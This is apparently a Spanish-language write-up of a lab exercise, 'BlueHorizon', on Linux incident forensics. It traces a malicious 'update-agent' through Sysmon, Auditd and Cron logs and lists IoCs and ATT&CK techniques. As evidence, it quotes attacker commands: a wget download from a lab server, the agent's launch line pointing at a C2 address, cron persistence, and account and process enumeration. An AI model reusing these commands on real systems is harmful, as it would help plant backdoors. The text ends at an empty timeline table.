---
title: "TheHackerLabs: BlueHorizon — Análisis forense Linux"
description: "Investigación DFIR de BlueHorizon mediante Sysmon, Auditd y Cron: análisis de procesos, indicadores de compromiso, persistencia y reconstrucción temporal."
date: 2026-12-18
last_modified_at: 2026-12-18
img: /assets/img/BlueHorizon/banner.webp
tags:
  - TheHackerLabs
  - Linux
  - DFIR
  - BlueTeam
  - Sysmon
  - Auditd
  - MITRE ATT&CK
---

![BlueHorizon — Análisis forense Linux](/secnotes/assets/img/BlueHorizon/banner.webp)

> Laboratorio autorizado de análisis forense. Los comandos históricos se presentan como evidencia, no como instrucciones para ejecutar el agente o contactar los servidores.

## TL;DR
Investigamos un agente malicioso en Debian 12 mediante los registros de Sysmon, Auditd y Cron. Reconstruimos la solicitud de descarga, la instalación, la persistencia y las actividades de reconocimiento, identificando indicadores de compromiso y técnicas MITRE ATT&CK. El análisis se realizó en una máquina virtual de laboratorio, sin privilegios administrativos.

## Reconocimiento del sistema

Antes de comenzar con la investigación forense, debemos identificar el sistema operativo sobre el que trabajaremos. Esto nos permitirá conocer las herramientas disponibles, la estructura de archivos y las posibles fuentes de registros.

```bash
cat /etc/os-release
```

![Identificación de Debian 12 y usuario investigador](/secnotes/assets/img/BlueHorizon/evidencia-02.webp)

Seguimos con la identificación del kernel y la identificación del usuario con el que estamos trabajando y sus privilegios.

```bash
uname -a
```

```bash
id
```

Esta información nos proporciona el contexto necesario para localizar las fuentes de evidencia, conocer nuestras limitaciones de acceso y reconstruir posteriormente una línea temporal del incidente.

## Identificación de fuentes de evidencia

Ahora que conocemos el sistema operativo, debemos descubrir dónde se almacenan los registros de actividad (logs)

![Inventario de registros en /var/log](/secnotes/assets/img/BlueHorizon/evidencia-04.webp)

```bash
ls -lah /var/log/
```

En Linux, gran parte de los logs se encuentran en el directorio `/var/log/`, mediante este comando podemos identificar los archivos de registros disponibles, sus permisos, propietarios, tamaños y fechas de modificación.

El objetivo de esta etapa es determinar qué fuentes de información podemos utilizar durante la investigación, sin modificar su contenido original.

## Investigación de usuarios y autenticaciones

El objetivo de esta etapa es detectar cuentas o accesos que puedan estar relacionados con el incidente investigado y establecer un contexto para el posterior análisis de procesos.

```bash
cat /etc/passwd
```

![Cuentas locales relevantes y directorios personales](/secnotes/assets/img/BlueHorizon/evidencia-05.webp)

```bash
ls -lah /home/
```

```bash
lastlog
```

![Últimos accesos y arranques históricos](/secnotes/assets/img/BlueHorizon/evidencia-07.webp)

La existencia de una cuenta desconocida no constituye por sí sola evidencia de actividad maliciosa, por lo que será necesario correlacionarla con otras fuentes de información.

## Delimitación temporal del incidente

Ahora necesitamos saber desde cuándo existen registros en el sistema y qué períodos de actividad podemos investigar. Esto nos permitirá reducir la cantidad de información que debemos analizar y diferenciar la actividad del atacante de nuestra propia actividad como investigadores.

```bash
journalctl --list-boots
```

`journalctl`= Consulta los registros del sistema
`--list-boots`= lista de arranques del sistema que tienen registros disponibles.

La salida de este comando nos da los registros, podemos ver actividad histórica durante agosto 2026 y nuestra actividad actual en diciembre. Por lo tanto, agosto será nuestro periodo inicial de investigación.

## Identificación de las herramientas de auditoría

Hasta el momento hemos realizado el reconocimiento del sistema, identificación de usuarios, localización de logs y delimitar el periodo de investigación.

El siguiente paso será descubrir que herramientas estaban registrando las actividades del equipo durante el incidente.

### Identificación de los servicios activos

```bash
systemctl --type=service --state=running
```

![Servicios activos](/secnotes/assets/img/BlueHorizon/evidencia-09.webp)

Debemos prestar atención a dos servicios:

`auditd.service` - Auditoría de actividades del sistema Linux.
`sysmon.service` - Monitorización de procesos y otras actividades del sistema.

Comprobamos el estado de `sysmon`

```bash
systemctl status sysmon
```

![Estado y configuración de Sysmon](/secnotes/assets/img/BlueHorizon/evidencia-10.webp)

y el mismo proceso para `auditd`

```bash
systemctl status auditd
```

Solo nos queda verificar si podemos acceder a las evidencias

```bash
journalctl -t sysmon | head -n 5 
```

```bash
head -n 5 /var/log/audit/audit.log
```

![Registros de Auditd e inventario de eventos Sysmon](/secnotes/assets/img/BlueHorizon/evidencia-12.webp)

No pudimos consultar `/opt/sysmon/config.xml` por restricciones de permisos. Continuamos utilizando los registros disponibles, sin modificar permisos ni configuraciones.

**Concepto aprendido**

Antes de analizar los registros, debemos conocer qué herramientas los generaron, dónde se almacenaron y qué información pueden proporcionarnos.

### Interpretación de los servicios activos

|Servicio|Función|Interés forense|
|---|---|---|
|`auditd.service`|Auditoría del sistema.|Alto|
|`sysmon.service`|Monitorización de procesos.|Alto|
|`systemd-journald.service`|Recolección de registros.|Alto|
|`ssh.service`|Acceso remoto mediante SSH.|Alto|
|`cron.service`|Ejecución de tareas programadas.|Medio|
|`systemd-logind.service`|Administración de sesiones.|Medio|
|`systemd-timesyncd.service`|Sincronización horaria.|Medio|
|`getty@tty1.service`|Acceso mediante consola local.|Medio|
|`user@1002.service`|Servicios del usuario investigador.|Bajo|

## Análisis de registros de Sysmon

Nuestro objetivo es comprobar qué información ha recopilado sysmon

```bash
journalctl -t sysmon | less
```

![Primeros registros históricos de Sysmon](/secnotes/assets/img/BlueHorizon/evidencia-14.webp)

Aquí tenemos una salida llena de información que puede ser confusa, solo debemos observar que dentro de los registros encontraremos campos como: `<EventID>1</EventID>`. El *EventID* es solo un identificador numérico que nos indica qué tipo de actividad se registró:

| EventID | Actividad                          |
| ------- | ---------------------------------- |
| 1       | Creación de un proceso.            |
| 3       | Conexión de red.                   |
| 4       | Cambio de estado de Sysmon.        |
| 5       | Finalización de un proceso.        |
| 11      | Creación de un archivo.            |
| 16      | Cambio de configuración de Sysmon. |

### Identificación de los tipos de eventos registrados

Ya comprobamos que podemos consultar los registros de Sysmon, Ahora necesitamos saber **Qué tipos de actividades quedaron registradas en el sistema**.

Para esto vamos a extraer los identificadores de eventos (EventID) y contar cuántas veces aparece cada uno.

Pero antes vamos a crearnos un alias del comando `journalctl -t sysmon -o cat` para acortar y simplificar los comandos que utilizaremos.

`alias logs='journalctl -t sysmon -o cat'`

Así, cada vez que queramos usar `journalctl -t sysmon -o cat`, solo tendremos que escribir `logs`

y `alias xml="sed 's/></>\n</g'"`

Entonces, el alias **logs** permite consultar directamente los registros de Sysmon, mientras que **xml** facilita su lectura separando las etiquetas XML en distintas líneas.

Si quieres practicar el filtrado con un registro ficticio, prueba [el ejercicio de grep en SecTools]({{ '/sectools/' | relative_url }}#grep).

Contabilizamos los tipos de eventos registrados:

```bash
logs | grep -oE '<EventID>[0-9]+</EventID>' | sort | uniq -c
```

![Conteo histórico de eventos Sysmon](/secnotes/assets/img/BlueHorizon/conteo.webp)

En la primera consulta encontramos 779 eventos de creación de procesos (ID 1), 1309 de finalización (ID 5), 8 de estado (ID 4) y 8 de configuración (ID 16). No observamos eventos de red (ID 3); las cantidades pueden aumentar durante la investigación.

Probamos los alias:

```bash
logs | xml | head -n 30
```

### Filtrado de eventos de creación de procesos

Identificaremos qué programas y comandos fueron ejecutados en el sistema durante el incidente

```bash
logs | grep '<EventID>1</EventID>' | head -n 1 | xml
```

Inicialmente seleccionamos un solo evento para comprender su estructura y familiarizarnos con los campos disponibles.
![Evento individual de creación de proceso](/secnotes/assets/img/BlueHorizon/evidencia-16.webp)

### Extracción de los comandos ejecutados

```bash
logs | grep '<EventID>1</EventID>' | xml | grep 'Name="CommandLine"' | less
```

![Extracción del campo CommandLine](/secnotes/assets/img/BlueHorizon/evidencia-17.webp)

Mediante este procedimiento conseguimos reducir considerablemente la información presentada en pantalla, visualizando únicamente los comandos registrados durante la creación de procesos.

El objetivo es identificar actividades potencialmente sospechosas, como descargas de archivos, modificaciones de permisos, ejecución de programas desconocidos y reconocimiento del sistema.

La identificación de estos comportamientos nos permitirá orientar las siguientes búsquedas y correlacionar los comandos con los procesos responsables de su ejecución.

### Inventario de ejecutables

Anteriormente utilizamos `CommandLine` para buscar información. Ahora realizaremos la búsqueda con el campo `Image`, este campo nos dará la ruta del ejecutable, mientras que `CommandLine` nos muestra cómo fue utilizado.

```bash
logs | grep '<EventID>1</EventID>' | xml | grep '^<Data Name="Image">' | sort -u | less
```

![Inventario de ejecutables: update-agent](/secnotes/assets/img/BlueHorizon/evidencia-19.webp)

`^`: Nos indica que la coincidencia debe encontrarse al principio de la línea.
`sort -u`: ordena los resultados y elimina los duplicados.

Ya tenemos el nombre del ejecutable sospechoso, podemos investigarlo de manera más específica

```bash
logs | grep update-agent | xml | less
```

Esta salida nos mostrará los eventos que contienen alguna referencia a `update-agent`

- `CommandLine`: cómo se ejecutó el programa.
- `UtcTime`: cuándo fue ejecutado.
- `User`: con qué usuario se ejecutó.
- `ParentImage`: qué programa lo originó.
- `CurrentDirectory`: desde qué directorio se ejecutó.

![Evento 631: copia del agente](/secnotes/assets/img/BlueHorizon/evidencia-20.webp)
![Evento 842: búsqueda del agente](/secnotes/assets/img/BlueHorizon/evidencia-21.webp)

### Investigación del ejecutable

Encontramos la primera evidencia de cómo el agente llegó a su ubicación definitiva.

#### Primera captura: copia del agente

|Campo|Valor|
|---|---|
|`EventRecordID`|631|
|`UtcTime`|2026-08-10 18:18:44.875|
|`Image`|`/usr/bin/cp`|
|`User`|`alpha`|
|`CurrentDirectory`|`/home/alpha/Descargas`|
|`ParentImage`|`/usr/bin/bash`|
|`ProcessId`|768|
|`ParentProcessId`|764|
El campo `CommandLine` contiene:

```text
cp update-agent /home/alpha/.local/share/.update/update-agent
```

Este registro nos dice que el usuario `alpha` ejecutó un comando para copiar el binario desde su directorio de Descargas hacia una carpeta oculta.

#### Segunda captura: búsqueda del agente

|Campo|Valor|
|---|---|
|`EventRecordID`|842|
|`UtcTime`|2026-08-10 18:54:12.077|
|`Image`|`/usr/bin/grep`|
|`CommandLine`|`grep update-agent`|
|`User`|`root`|
|`CurrentDirectory`|`/root/`|
|`ParentImage`|`/usr/bin/bash`|

### Aislar la ejecución del agente

Nuestra búsqueda anterior encontró todos los eventos que mencionan `update-agent`, incluyendo copias y búsquedas.

Ahora queremos encontrar únicamente el momento en el que se ejecutó el propio binario.

Para ello, filtraremos directamente por el campo `Image`.

```bash
logs | grep 'Name="Image">/home/alpha/' | xml | less
```

Este comando selecciona los eventos cuyo ejecutable está ubicado dentro del directorio personal de `alpha`.

**La diferencia fundamental es:**

|Búsqueda|Resultado|
|---|---|
|`grep update-agent`|Cualquier evento que mencione al agente.|
|`grep 'Name="Image">/home/alpha/'`|Eventos cuyo ejecutable pertenece a esa ruta.|

![Evento 639: ejecución del agente](/secnotes/assets/img/BlueHorizon/evidencia-22.webp)

### Confirmación de la ejecución del agente malicioso

Ahora encontramos el evento que estábamos buscando. A diferencia del registro anterior, donde se ejecutaba `cp`, en este evento el campo `Image` corresponde directamente al binario sospechoso.

Esto confirma la creación del proceso del agente; no demuestra por sí solo que la conexión C2 se estableciera.

#### Interpretación de la evidencia

|Campo|Valor encontrado|
|---|---|
|`EventID`|1|
|`EventRecordID`|639|
|`UtcTime`|2026-08-10 18:18:44.894|
|`ProcessId`|770|
|`User`|alpha|
|`CurrentDirectory`|`/home/alpha/Descargas`|
|`ParentImage`|`/usr/bin/bash`|
|`ParentProcessId`|764|
|`ParentUser`|alpha|

#### Análisis del campo CommandLine

En este campo encontramos la configuración utilizada durante la ejecución del agente.

| Argumento registrado                            | Interpretación                               |
| ----------------------------------------------- | -------------------------------------------- |
| `/home/alpha/.local/share/.update/update-agent` | Ruta del binario malicioso.                  |
| `-server`                                       | Parámetro que identifica el servidor C2.     |
| `http://192.168.100.206:8888`                   | Dirección y puerto del servidor configurado. |
| `-group botnet`                                 | Grupo al que pertenece el agente.            |
### Investigar los comandos ejecutados por el agente

Ya sabemos cómo se inició el agente. Ahora queremos descubrir **qué acciones realizó después de su ejecución**.

Para ello, buscaremos los procesos que tienen a `update-agent` como proceso padre.

Ejecuta:

```bash
logs | grep 'Name="ParentImage">' | grep update-agent | xml | less
```

El primer filtro es amplio y puede devolver eventos que mencionan al agente en otros campos. Por ello, refinamos la búsqueda a continuación y verificamos el `ParentProcessGuid` cuando está disponible.

**Concepto importante:** hasta ahora investigamos el campo `Image` para identificar al agente. Ahora utilizaremos `ParentImage` para descubrir los procesos que pudo generar.

### Análisis del comportamiento del agente

Nuestro objetivo es descubrir qué acciones realizó `update-agent` después de iniciarse.

Para ello, utilizaremos el campo `ParentImage`, que identifica el ejecutable que originó un proceso.

```bash
logs | grep 'Name="ParentImage">[^<]*update-agent</Data>' | xml | less
```

Con este filtro encontramos anteriormente el evento 646.

#### Interpretación de la evidencia

|Campo|Valor|
|---|---|
|`EventRecordID`|646|
|`UtcTime`|2026-08-10 18:18:46.154|
|`Image`|`/usr/bin/dash`|
|`ProcessId`|780|
|`ParentProcessId`|770|
|`User`|alpha|
|`ParentImage`|update-agent|
![Evento 646: actividad antiforense](/secnotes/assets/img/BlueHorizon/antiforense.webp)

### Identificación de técnicas antiforenses

En el evento 646 encontramos una instrucción orientada a vaciar el archivo `.bash_history` y manipular la variable `HISTFILE`.

Esta actividad corresponde a un intento de eliminación de rastros, conocido como **antiforense**.

Podemos clasificar este comportamiento mediante la técnica [MITRE ATT&CK T1070.003 — Clear Command History](https://attack.mitre.org/techniques/T1070/003/)

### Identificación de la enumeración de usuarios locales

Encontramos el evento **671**, que registra un comando destinado a obtener los nombres de los usuarios existentes en el sistema.

```bash
logs | grep /etc/passwd | xml | less
```

![Evento 671: enumeración de usuarios](/secnotes/assets/img/BlueHorizon/evidencia-23.webp)
#### Interpretación de la evidencia

|Campo|Valor encontrado|
|---|---|
|`EventID`|1|
|`EventRecordID`|671|
|`UtcTime`|2026-08-10 18:32:31.790|
|`Image`|`/usr/bin/dash`|
|`ProcessId`|797|
|`User`|`alpha`|
|`CurrentDirectory`|`/home/alpha/Descargas`|
|`ParentProcessId`|770|
|`ParentImage`|No registrado|
|`ParentProcessGuid`|GUID nulo|

#### Análisis del comando encontrado

El campo `CommandLine` contiene:

```text
sh -c cut -d: -f1 /etc/passwd | grep -v '_' | grep -v '#'
```

Vamos a entender qué pretendía hacer este comando.

|Instrucción|Función|
|---|---|
|`sh -c`|Ejecutar instrucciones mediante un intérprete de comandos.|
|`cut -d:`|Utilizar los dos puntos como separador.|
|`-f1`|Extraer el primer campo.|
|`/etc/passwd`|Archivo de cuentas locales.|
|`grep -v '_'`|Excluir líneas que contienen guiones bajos.|
|`grep -v '#'`|Excluir líneas que contienen el carácter numeral.|

### Corroborar la relación entre procesos

Vamos a buscar todos los eventos de creación de procesos que tengan al PID 770 como padre.

```bash
logs | grep '<EventID>1</EventID>' | grep 'Name="ParentProcessId">770</Data>' | xml | less
```

Así podremos descubrir otros comandos que no encontramos mediante el campo `ParentImage`.

**Concepto aprendido:** cuando una fuente de evidencia presenta información incompleta, debemos cambiar nuestra estrategia de búsqueda y correlacionar otros campos disponibles.

![Evento 646: proceso hijo del agente](/secnotes/assets/img/BlueHorizon/evidencia-24.webp)

### Correlación de eventos mediante el PID

Durante la investigación observamos que algunos eventos no proporcionaban información sobre el ejecutable padre mediante el campo `ParentImage`.

Para superar esta limitación, utilizamos el campo `ParentProcessId`, tomando como referencia el PID 770 correspondiente al agente malicioso.

```bash
logs | grep 'Name="ParentProcessId">770</Data>' | xml | grep -E 'EventRecordID|UtcTime|CommandLine|CurrentDirectory'
```

Este procedimiento nos permite recuperar posibles actividades relacionadas con el agente y reducir la información presentada a los campos necesarios para reconstruir una línea temporal.

Sin embargo, debemos considerar que Linux puede reutilizar los identificadores de procesos. Por ello, es necesario contrastar las fechas, los usuarios, los arranques del sistema y los GUID disponibles antes de confirmar las relaciones entre eventos.

**Concepto aprendido: correlación de eventos.**

Hasta ahora hemos utilizado tres formas diferentes de investigar un proceso:

| Campo             | Utilidad                                                      |
| ----------------- | ------------------------------------------------------------- |
| `Image`           | Identificar un ejecutable.                                    |
| `ParentImage`     | Identificar los procesos que generó.                          |
| `ParentProcessId` | Buscar relaciones cuando falta información del proceso padre. |

![Correlación de actividades de reconocimiento](/secnotes/assets/img/BlueHorizon/evidencia-25.webp)

### Identificación de actividades de reconocimiento

Ahora encontramos una secuencia de comandos que nos permite comprender mejor el comportamiento del atacante.

Después de enumerar los usuarios locales mediante `/etc/passwd`, comenzó a buscar los procesos asociados a diferentes cuentas del sistema.

#### Interpretación de los resultados

Todos los siguientes eventos corresponden al 10 de agosto de 2026, en horario UTC.

|Hora|EventRecordID|CommandLine|
|---|---|---|
|18:32:31|671|Enumeración de usuarios mediante `/etc/passwd`|
|18:33:34|684|`sh -c ps aux \| grep alpha`|
|18:33:58|702|`sh -c ps aux \| grep bin`|
|18:34:22|720|`sh -c ps aux \| grep games`|
|18:34:55|744|`sh -c ps aux \| grep news`|
|18:35:19|763|`sh -c ps aux \| grep www-data`|
|18:35:43|781|`sh -c ps aux \| grep irc`|
|18:35:59|793|`sh -c ps aux \| grep systemd-network`|
|18:36:15|805|`sh -c ps aux \| grep messagebus`|
|18:36:31|817|`sh -c ps aux \| grep massive-attack`|

### Interpretación de las actividades de reconocimiento

Al correlacionar los eventos mediante el identificador del proceso padre, conseguimos identificar una secuencia de comandos asociados a actividades de reconocimiento del sistema.

Inicialmente, observamos una enumeración de las cuentas locales mediante la lectura del archivo `/etc/passwd`. Posteriormente, encontramos múltiples ejecuciones del comando `ps aux`, utilizando `grep` para buscar referencias a diferentes usuarios del sistema.

Estas actividades fueron registradas entre las 18:32:31 y las 18:36:31 UTC del 10 de agosto de 2026.

El análisis del campo `CurrentDirectory` permitió identificar que los comandos fueron ejecutados desde el mismo directorio de trabajo:

```text
/home/alpha/Descargas
```

Los comportamientos identificados son compatibles con las siguientes técnicas de MITRE ATT&CK:

- T1087.001 — Local Account Discovery.

- T1057 — Process Discovery.

- T1070.003 — Clear Command History.

La correlación de los eventos permitió reconstruir una secuencia de actividades que comprende la ejecución del agente, un intento de eliminación de rastros y el posterior reconocimiento del sistema.

Debido a que algunos registros carecen de información completa sobre el proceso padre, la atribución de estas actividades al agente se sustenta en la coincidencia del PID y el contexto temporal, aunque requiere corroboración adicional.

## Corroboración de evidencias mediante Auditd

Hasta ahora hemos utilizado principalmente Sysmon para reconstruir las actividades del atacante. Sin embargo, también tenemos acceso a los registros de Auditd.

El objetivo de esta etapa es verificar si ambas herramientas registraron la misma actividad.

### Búsqueda de evidencias

Ejecutamos:

```bash
grep -a '/etc/passwd' /var/log/audit/audit.log | less
```

El parámetro `-a` permite tratar el archivo como texto, incluso cuando `grep` detecta contenido binario.

En nuestra investigación anterior encontramos el siguiente registro:

```bash
type=EXECVE msg=audit(1786386752.597:429):
argc=4 a0="cut" a1="-d:" a2="-f1" a3="/etc/passwd"
```

#### Interpretación del registro

|Campo|Significado|
|---|---|
|`EXECVE`|Ejecución de un programa.|
|`argc=4`|Número de argumentos registrados.|
|`a0="cut"`|Programa ejecutado.|
|`a1="-d:"`|Separador de campos.|
|`a2="-f1"`|Extracción del primer campo.|
|`a3="/etc/passwd"`|Archivo consultado.|

![Evento 674: ejecución de cut](/secnotes/assets/img/BlueHorizon/cut.webp)

![Registros EXECVE de Auditd](/secnotes/assets/img/BlueHorizon/auditd.webp)

**Concepto aprendido: corroboración de evidencias.**

La utilización de distintas fuentes de registros permite aumentar la confianza de los hallazgos y reducir la dependencia de una única herramienta de monitorización.

La marca temporal de Auditd equivale a 2026-08-10 18:32:32.597 UTC, aproximadamente 0,802 segundos después del evento 674 de Sysmon (18:32:31.795 UTC). Los argumentos coinciden; esta comparación respalda la actividad, aunque no demuestra por sí sola que ambos registros correspondan a una única ejecución.

## Investigación del origen de la infección

Hasta ahora hemos descubierto qué hizo el agente después de ejecutarse. Sin embargo, todavía nos falta responder una pregunta fundamental:

**¿Cómo llegó el agente malicioso al equipo?**

Para descubrirlo, debemos retroceder en nuestra línea temporal.

### Investigación de posibles descargas

Utilizaremos el alias `logs` para buscar ejecuciones de `wget`.

```bash
logs | grep 'Name="Image">/usr/bin/wget</Data>' | xml | less
```

![Evento 568: solicitud de descarga](/secnotes/assets/img/BlueHorizon/evidencia-26.webp)
Buscamos directamente el campo `Image` para evitar encontrar comandos que simplemente mencionen la palabra `wget`.

Debemos prestar atención a:

|Campo|Qué queremos descubrir|
|---|---|
|`CommandLine`|Archivo descargado y URL de origen.|
|`UtcTime`|Momento de la descarga.|
|`User`|Usuario que realizó la acción.|
|`CurrentDirectory`|Directorio desde el que se ejecutó.|

### Identificación de la descarga inicial

Encontramos una evidencia importante. El evento **568** registra la ejecución de `wget` para descargar un archivo comprimido desde un servidor HTTP.

#### Interpretación de la evidencia

|Campo|Valor encontrado|
|---|---|
|`EventID`|1|
|`EventRecordID`|568|
|`UtcTime`|2026-08-10 18:08:52.572|
|`Image`|`/usr/bin/wget`|
|`ProcessId`|727|
|`User`|`alpha`|
|`CurrentDirectory`|`/home/alpha/Descargas`|
|`ParentImage`|`/usr/bin/bash`|
|`ParentProcessId`|722|

En el campo `CommandLine` encontramos el siguiente comando histórico:

```text
wget http://192.168.100.198:8080/herramienta-util-v2.tar.gz
```

### Análisis de la descarga

|Elemento|Valor|
|---|---|
|Servidor de descarga|`192.168.100.198`|
|Puerto|`8080`|
|Protocolo|HTTP|
|Archivo|`herramienta-util-v2.tar.gz`|
|Formato|Archivo TAR comprimido con Gzip|

El nombre del archivo podría estar relacionado con una herramienta aparentemente legítima. Sin embargo, todavía debemos investigar su contenido y su relación con el agente malicioso.

### Investigación de la extracción del archivo

Para conocer qué ocurrió con el archivo descargado, buscamos referencias al paquete en los registros históricos:

```bash
logs | grep 'herramienta-util-v2.tar.gz' | xml | less
```

No necesitamos descargar ni ejecutar ningún archivo.

### Inspección del archivo comprimido

A las 18:12:39.254 UTC, Sysmon registró el comando histórico `tar tf herramienta-util-v2.tar.gz`. El parámetro `t` lista el contenido del paquete y `f` especifica el archivo. Esta operación no demuestra una extracción.

![Inspección del archivo comprimido](/secnotes/assets/img/BlueHorizon/evidencia-27.webp)

### Extracción del archivo comprimido

Ahora encontramos evidencia de que el usuario ejecutó un comando destinado a extraer el contenido del archivo descargado.

En el campo `CommandLine` aparece:

```text
tar -xzf herramienta-util-v2.tar.gz
```

![Extracción del archivo comprimido](/secnotes/assets/img/BlueHorizon/evidencia-28.webp)

#### Interpretación del comando

|Parámetro|Función|
|---|---|
|`tar`|Herramienta de gestión de archivos empaquetados.|
|`-x`|Extrae el contenido.|
|`-z`|Utiliza Gzip para la descompresión.|
|`-f`|Especifica el archivo que se procesará.|

#### Interpretación de la evidencia

|Campo|Valor encontrado|
|---|---|
|`UtcTime`|2026-08-10 18:12:39.743|
|`Image`|`/usr/bin/tar`|
|`ProcessId`|746|
|`User`|`alpha`|
|`CurrentDirectory`|`/home/alpha/Descargas`|
|`ParentProcessId`|722|
|`ParentImage`|`/usr/bin/bash`|
|`ParentUser`|`alpha`|

Existe un detalle interesante: el PID 722 y el `ParentProcessGuid` coinciden con los del proceso padre de `wget` que encontramos anteriormente.

### Investigación de la instalación

Ahora necesitamos descubrir qué ocurrió después de extraer el archivo.

Buscaremos referencias a posibles scripts de instalación dentro de los registros.

```bash
logs | xml | grep 'Name="CommandLine"' | grep -i install | less
```

![Referencias al instalador](/secnotes/assets/img/BlueHorizon/evidencia-29.webp)

Encontramos referencias a un archivo llamado `Install.sh`, que posiblemente está relacionado con la instalación del agente malicioso.

En la captura aparecen varias acciones interesantes. Su atribución requiere revisar cada evento completo.

#### Interpretación de los comandos

|Comando registrado|Interpretación|
|---|---|
|`chmod +x Install.sh`|Otorga permisos de ejecución al script.|
|`cat Install.sh`|Consulta el contenido del script.|
|`/bin/bash ./Install.sh`|Ejecuta el script mediante Bash.|
|`grep -E payload\|update-agent\|Install`|Busca referencias a elementos relacionados con el agente.|
|`rm -f /home/alpha/Descargas/Install.sh`|Intenta eliminar el script de instalación.|

También aparecen procesos relacionados con `apt.systemd.daily`, que corresponden aparentemente a tareas habituales del gestor de paquetes de Debian.

### Investigar la ejecución del instalador

Ahora que conocemos el nombre del script, vamos a buscar específicamente el evento de su ejecución.

```bash
logs | grep 'Name="CommandLine">/bin/bash ./Install.sh</Data>' | xml | less
```

Necesitamos conocer la hora exacta, el usuario y el proceso padre para relacionar esta ejecución con la instalación del agente.

![Ejecución de Install.sh](/secnotes/assets/img/BlueHorizon/evidencia-30.webp)

### Confirmación de la ejecución del instalador

Una vez identificado el script `Install.sh`, realizamos una búsqueda específica para recuperar el evento correspondiente a su ejecución.

```bash
logs | grep 'Name="CommandLine">/bin/bash ./Install.sh</Data>' | xml | less
```

Encontramos que el script fue ejecutado el 10 de agosto de 2026 a las 18:18:42.735 UTC, bajo la cuenta del usuario `alpha` y desde el directorio `/home/alpha/Descargas`.

El dato más relevante de este evento es su identificador de proceso (PID 764).

Al compararlo con los registros obtenidos anteriormente, comprobamos que este mismo proceso aparece como padre de las operaciones de copia y ejecución del agente malicioso.

La coincidencia de los identificadores y GUID permite confirmar la relación entre el instalador y el agente.

De esta manera, conseguimos reconstruir gran parte de la cadena de infección, desde la solicitud de descarga del archivo comprimido hasta la ejecución del agente malicioso.

**Concepto aprendido: reconstrucción del árbol de procesos.**

La correlación de procesos padre e hijo permite identificar el origen de una actividad maliciosa, incluso cuando no tenemos acceso al contenido original del script que la generó.

### Investigar todas las acciones del instalador

Ahora que conocemos el PID del instalador, podemos investigar qué otros procesos generó.

Ejecuta:

```bash
logs | grep 'Name="ParentProcessId">764</Data>' | xml | grep -E 'UtcTime|CommandLine' | less
```

**¿Qué buscamos?**

- Creación de directorios.

- Copia de archivos.

- Modificación de permisos.

- Ejecución de programas.

- Posibles mecanismos de persistencia.
![Procesos generados por el instalador](/secnotes/assets/img/BlueHorizon/evidencia-31.webp)

### Reconstrucción de las acciones del instalador

Con esta captura conseguimos reconstruir el comportamiento de `Install.sh` sin necesidad de acceder al contenido original del script.

Además, encontramos una nueva evidencia importante: **la ejecución de** `crontab`**, que podría estar relacionada con un mecanismo de persistencia.**

#### Interpretación de los eventos

Todos los acontecimientos corresponden al 10 de agosto de 2026, en horario UTC.

|Hora|Comando registrado|Interpretación|
|---|---|---|
|18:18:42.737|`sleep 1`|Espera de un segundo.|
|18:18:43.865|`sleep 1`|Segunda espera.|
|18:18:44.869|`mkdir -p`|Creación del directorio oculto `.update`.|
|18:18:44.875|`cp update-agent ...`|Copia del agente.|
|18:18:44.893|`chmod +x ...`|Asignación de permisos de ejecución.|
|18:18:44.894|`crontab -`|Posible configuración de una tarea programada.|
|18:18:44.894|`nohup ...`|Inicio del agente independiente de la sesión.|
|18:18:44.894|`update-agent ...`|Ejecución del agente malicioso.|

## Investigación de persistencia

Ahora vamos a buscar todos los acontecimientos históricos relacionados con `crontab`.

```bash
logs | grep 'Name="Image">/usr/bin/crontab</Data>' | xml | less
```

Buscaremos el usuario responsable, los horarios y el contexto de ejecución.

![Consulta de crontab por root](/secnotes/assets/img/BlueHorizon/evidencia-32.webp)

### Confirmación mediante los registros de Cron

Hasta ahora seguimos viendo registros de Sysmon. Cambiaremos nuestra fuente de evidencia para consultar directamente el servicio Cron.

Sal de `less` presionando `q` y ejecuta:

```bash
journalctl -u cron | grep alpha | less
```

Buscaremos especialmente los siguientes indicadores:

|Indicador|Significado|
|---|---|
|`REPLACE`|Sustitución de tareas programadas.|
|`CMD`|Ejecución de una tarea programada.|
|`update-agent`|Referencia al agente malicioso.|

![Lanzamientos del agente mediante Cron](/secnotes/assets/img/BlueHorizon/evidencia-33.webp)

### Confirmación de persistencia mediante Cron

Los registros del servicio Cron confirman que existía una tarea programada destinada a iniciar el agente malicioso bajo la cuenta del usuario `alpha`.

A diferencia de los eventos anteriores de Sysmon, estos registros muestran que Cron llegó a lanzar la tarea.

#### Interpretación de los registros

|Campo|Valor encontrado|
|---|---|
|Servicio|CRON|
|Usuario|`alpha`|
|UID|1001|
|Ejecutable|`/home/alpha/.local/share/.update/update-agent`|
|Servidor C2 configurado|`192.168.100.206:8888`|
|Grupo|`botnet`|
|Salida estándar|Redirigida a `/dev/null`|
|Salida de errores|Redirigida a `/dev/null`|
|Ejecución|Segundo plano|

### ¿Qué significan los mensajes de Cron?

|Mensaje|Interpretación|
|---|---|
|`session opened`|Apertura de una sesión para ejecutar la tarea.|
|`(alpha) CMD`|Comando lanzado bajo la cuenta alpha.|
|`session closed`|Cierre de la sesión de Cron.|

Los registros muestran lanzamientos el 10, 11, 12 y 14 de agosto y el 17 de diciembre de 2026. Su proximidad con los arranques es compatible con `@reboot`, pero no se verificó la expresión de programación original ni el éxito de cada lanzamiento.

## Indicadores de compromiso (IoC)

Un indicador de compromiso es un elemento observable que puede ayudar a identificar una actividad maliciosa en un sistema.

En una investigación real, estos indicadores pueden incorporarse a un SIEM para buscar evidencias de actividades similares en otros equipos.

### Indicadores identificados

|Tipo|Indicador|
|---|---|
|Binario malicioso|`update-agent`|
|Archivo comprimido|`herramienta-util-v2.tar.gz`|
|Script de instalación|`Install.sh`|
|Directorio oculto|`/home/alpha/.local/share/.update/`|
|Usuario afectado|`alpha`|
|Directorio de trabajo|`/home/alpha/Descargas`|
|Servidor de descarga|`192.168.100.198`|
|Puerto de descarga|`8080`|
|Servidor C2 configurado|`192.168.100.206`|
|Puerto C2|`8888`|
|Grupo del agente|`botnet`|
|Mecanismo de persistencia|Cron|

El SHA-256 del agente registrado en el evento 639 es `c2c2c4e25340a3f550b0b0797a9678286d037b42ed418b824367a1c4a3f6878b`. Se trata del hash histórico reportado por Sysmon, no de una comprobación independiente del archivo actual.

Las direcciones IP son privadas y pertenecen al escenario del laboratorio. Los argumentos identifican destinos configurados, no conexiones verificadas.

Los nombres de usuario y directorios aportan contexto a la investigación, pero no constituyen por sí solos indicadores de actividad maliciosa.

## Línea temporal del incidente

Todos los horarios de esta tabla corresponden al 10 de agosto de 2026, en UTC.

|Hora|Actividad|Evidencia|
